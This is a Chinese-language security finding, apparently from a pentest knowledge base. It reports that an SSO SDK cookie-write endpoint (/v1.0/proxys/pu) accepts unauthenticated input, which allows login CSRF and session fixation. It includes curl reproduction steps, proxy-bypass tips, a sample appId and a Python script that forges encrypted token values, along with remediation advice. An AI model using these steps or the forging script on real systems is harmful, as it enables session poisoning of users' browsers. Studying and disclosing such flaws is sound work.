# UC SDK v1.0 SDP Web SDK /v1.0/proxys/pu 未认证写入 SSO 令牌 Cookie

## 一、结论

新版 SDP Web SDK 的 Cookie 写入代理 **`GET /v1.0/proxys/pu`** 对调用方**不做任何校验**（无 Cookie / Authorization / 来源 / 签名校验），把 query 里的 `ssoToken` 原样写入 SSO 槽位 Cookie：

```
GET /v1.0/proxys/pu?appId=<appId>&ssoToken=<urlencode(base64(DES-ECB(...)))>
->
HTTP/2 200
set-cookie: <appId>SSOPASSWORTAuthorization=<值>; Max-Age=624800; Expires=<+约 7.2 天>; Path=/; SameSite=None; Secure; HttpOnly
null({"$headers":"","$status":"200","$status_text":"OK","$body":{"val":"<同一值 URL 编码>"}})
```

配套的读接口 **`GET /v1.0/proxys/pl?appId=<appId>`** 会把该 Cookie 原样回吐（`{"val":"<密文>"}`），它是新版 SDK `isLogin()` 的登录态数据源。因此匿名写 + 原样读构成完整闭环：**验证者可把自选的 token_info 投进受害者浏览器 → SSO 会话固定 / 登录 CSRF**（SameSite=None 允许跨站发起写入）。

边界（别夸大）：服务端真实身份判定仍依赖 `access_token + MAC`，仅有伪造 Cookie **不能凭空冒用他人账号**；本条成立的是"未认证写 Cookie + 客户端采纳"的会话投毒能力。

## 二、前置条件

1. 能直连 UC SDK / SDP 主机 443。本环境用独立 VPS 出口；平台/企业 CONNECT 代理常见 502、0 字节假阴性 → 必须 `curl --noproxy '*'`，需要时 `--resolve` 钉 IP 保 SNI。
2. `pip install pycryptodome`（仅用 DES-ECB）。
3. 无需任何凭据。`appId` 与派生密钥都是公开值：
   - `appId` 可由零认证的 `getComponenets` 取得，或直接读前端静态配置；
   - DES 密钥由 appId 自身派生（见第五节），前端包里即可还原。
4. 若要演示"活会话"，需要一对自建 access_token/mac_key（可选，端点本身不校验）。

## 三、端点与数据格式

| 用途 | 端点 | 关键参数 |
|---|---|---|
| 零认证取 appId | `/v0.9/ucsdk/proxy/getComponenets` | `code=<login url with app_id=>` |
| **写入 Cookie（本条核心）** | `/v1.0/proxys/pu` | `appId`、`ssoToken`（URL 编码的 base64 密文） |
| **回读 Cookie（isLogin 数据源）** | `/v1.0/proxys/pl` | `appId` |
| 前端实现依据 | `oms-admin-web` 的 `sdp.js` | `pushCookie()` / `pullCookie()` |

`pushCookie()` 拼的 URL 形如：

```
/v1.0/proxys/pu?appId=<iso>&ssoToken=<access_token$$mac_key$$user_id$$auth_id$$diff$$expires_at 的密文>
```

**新版 token_info 为 6 字段**（旧版为 5 字段 `access_token$$refresh_token$$mac_key$$user_id$$diff`）：

```
access_token$$mac_key$$user_id$$auth_id$$diff$$expires_at
```

## 四、最小复现（三步，全程无凭据）

### 1) 取 appId（示例值属公开常量）
```bash
curl -sS --noproxy '*' \
  'https://<uc-host>/v0.9/ucsdk/proxy/getComponenets?code=https%3A%2F%2F<uc-host>%2Fpassport%2Flogin.html%3Fapp_id%3Dnd'
# -> 200 {"callbackCount":0,"item":[...],"org_id":<数字>,"org_name":"...","app_id":"<appId>"}
#    实测样例 appId=nd481036337156
```

### 2) 一发定性：匿名写 Cookie
```bash
curl -sS --noproxy '*' -D- -o /dev/null \
  'https://<uc-host>/v1.0/proxys/pu?appId=<appId>&ssoToken=DUMMY'
# -> HTTP/2 200
#    set-cookie: <appId>SSOPASSWORTAuthorization=DUMMY; Max-Age=624800; Path=/; SameSite=None; Secure; HttpOnly
```
判据：请求没带任何 Cookie/Authorization，响应头里出现**原样**的 DUMMY，且 `SameSite=None; Secure`（可跨站写入）。

### 3) 回读确认（客户端会把它当登录态）
```bash
curl -sS --noproxy '*' \
  -b '<appId>SSOPASSWORTAuthorization=<上一步写入的值>' \
  'https://<uc-host>/v1.0/proxys/pl?appId=<appId>'
# -> null({"$headers":"","$status":"200","$status_text":"OK","$body":{"val":"<同一密文>"}})

# 阴性对照：不带 Cookie
curl -sS --noproxy '*' 'https://<uc-host>/v1.0/proxys/pl?appId=<appId>'
# -> null({...,"$body":{"val":""}})
```
注意 `+` 在 URL/表单解码中会变空格，比较前先做 `unquote` / `unquote_plus` 归一。

## 五、离线构造任意 6 字段 token_info

密钥派生（对应 SDK 的 `getOSAndBrowserKey()`：以 appId 为熵源）：

```python
import base64, urllib.parse
from Crypto.Cipher import DES

def des_ecb_b64(key: bytes, plain: bytes) -> str:
    k = key[:8].ljust(8, b"\x00")
    ct = DES.new(k, DES.MODE_ECB).encrypt(plain)
    return base64.b64encode(ct).decode()

app_id = b"<appId>"                              # 例：nd481036337156
k1 = des_ecb_b64(app_id, app_id)                 # K1 = base64(DES-ECB(appId[:8], appId))，作第二层密钥

# 新版 6 字段
token_info = b"<access_token>$$<mac_key>$$<user_id>$$<auth_id>$$<diff>$$<expires_at>"
pt = token_info.ljust(480, b"\x00")              # 按 DES 块补齐；长度常量以 sdp.js 实际值为准
sso = des_ecb_b64(k1.encode(), pt)               # 注意：第二层 key = K1 字符串的前 8 字节

print(urllib.parse.quote(sso, safe=""))          # 直接作为 ssoToken 参数
```

把输出打到第 2 步的 `ssoToken`，再用第 3 步回读；本地用同一密钥解密回读值，逐字段应等于输入（`+`/空格差异先归一）。这一步证明"任意 token_info 可固化进受害者浏览器"。

## 六、影响与边界

**成立**
- 任意匿名者（不需要账号、Cookie、Token）可向任意能访问该 URL 的浏览器写入自选 `SSOPASSWORTAuthorization`。
- 写入值被 `/v1.0/proxys/pl?appId=` 原样回吐，即新版 SDK 的 `isLogin()` 会采纳它。
- `SameSite=None; Secure` → 跨站页面可发起写入（`img`/`fetch`/表单），构成登录 CSRF / SSO 会话固定；也可覆写受害者自身 Cookie 造成强制下线。
- 6 字段格式与当前前端一致，比旧 5 字段格式更"合法"，更不易被前端判空丢弃。

**不成立（必须做的阴性对照，防误报为身份冒用）**
- 仅靠伪造 Cookie 直接调业务接口仍会因 MAC/user_id 校验失败返回 `mac_error` / `SDK/unvalid token`；身份由 `access_token + MAC` 决定。
- 本端点未复现出旧版那种 `ssoToken` 内嵌 `; Domain=.<父域>` 的属性注入（`pu` 对值做了 URL 编码回显），**不要照搬旧条目的跨子域结论**。

## 七、与旧端点 /v0.9/ucsdk/proxy/pushCookie 的差异

| 维度 | 旧（知识库 #712 / finding#646） | 本条（finding#662） |
|---|---|---|
| 写入端点 | `/v0.9/ucsdk/proxy/pushCookie` | `/v1.0/proxys/pu` |
| 回读端点 | `/v0.9/ucsdk/proxy/pullCookie` | `/v1.0/proxys/pl` |
| 参数 | `ssoToken` + `appTenantId` | `appId` + `ssoToken` |
| token_info | 5 字段（含 refresh_token） | **6 字段**（`access_token$$mac_key$$user_id$$auth_id$$diff$$expires_at`） |
| Cookie 属性 | Max-Age=604800 | Max-Age=624800 |
| 属性注入 | 已验证 `; Domain=` 跨子域 | 未见（值被 URL 编码） |
| 响应形态 | `null({"statusCode":1})` | `null({"$headers":..,"$body":{"val":..}})` |

同一根因（Cookie 写入代理零校验）的**新暴露面**：v1.0 端点更贴近当前前端，旧版加固不代表新版修好；反之亦然。排查时两个命名空间都要打。

## 八、常见失败原因

1. 走 CONNECT 代理/出口不在准入名单 → 502、0 字节，换 `--noproxy '*'` 直连并钉 IP。
2. 只看 body（`null({...})` 包装）忽略响应头。
3. `ssoToken` 未 URL 编码，base64 的 `+ / =` 被网关截断或改写。
4. 密钥层次搞错：第一层用 `appId[:8]` 加密 appId 得 K1 字符串，第二层用 **K1[:8]** 加密 token_info。
5. padding 未按 8 字节对齐 → 回读解密乱码。
6. `appId` 写错/大小写不符 → Cookie 名前缀不匹配，前端读不到。
7. 用伪造 Cookie 打业务接口得 `mac_error` 就判"不成立"——那是预期阴性对照。

## 九、修复建议

1. `/v1.0/proxys/pu` 禁止匿名：校验服务端签发的短时令牌（HMAC + 过期 + 绑定来源会话），不再原样落盘客户端输入。
2. 服务端生成 Cookie 值，密钥改为高熵服务端密钥，禁止用公开 appId 派生。
3. Cookie 加 `SameSite=Lax/Strict` + `__Host-` 前缀；限制 `Max-Age`。
4. `/v1.0/proxys/pl` 停止向任意调用方回吐 Cookie，加来源/CSRF 校验（对齐旧版 pullCookie 的同类问题）。
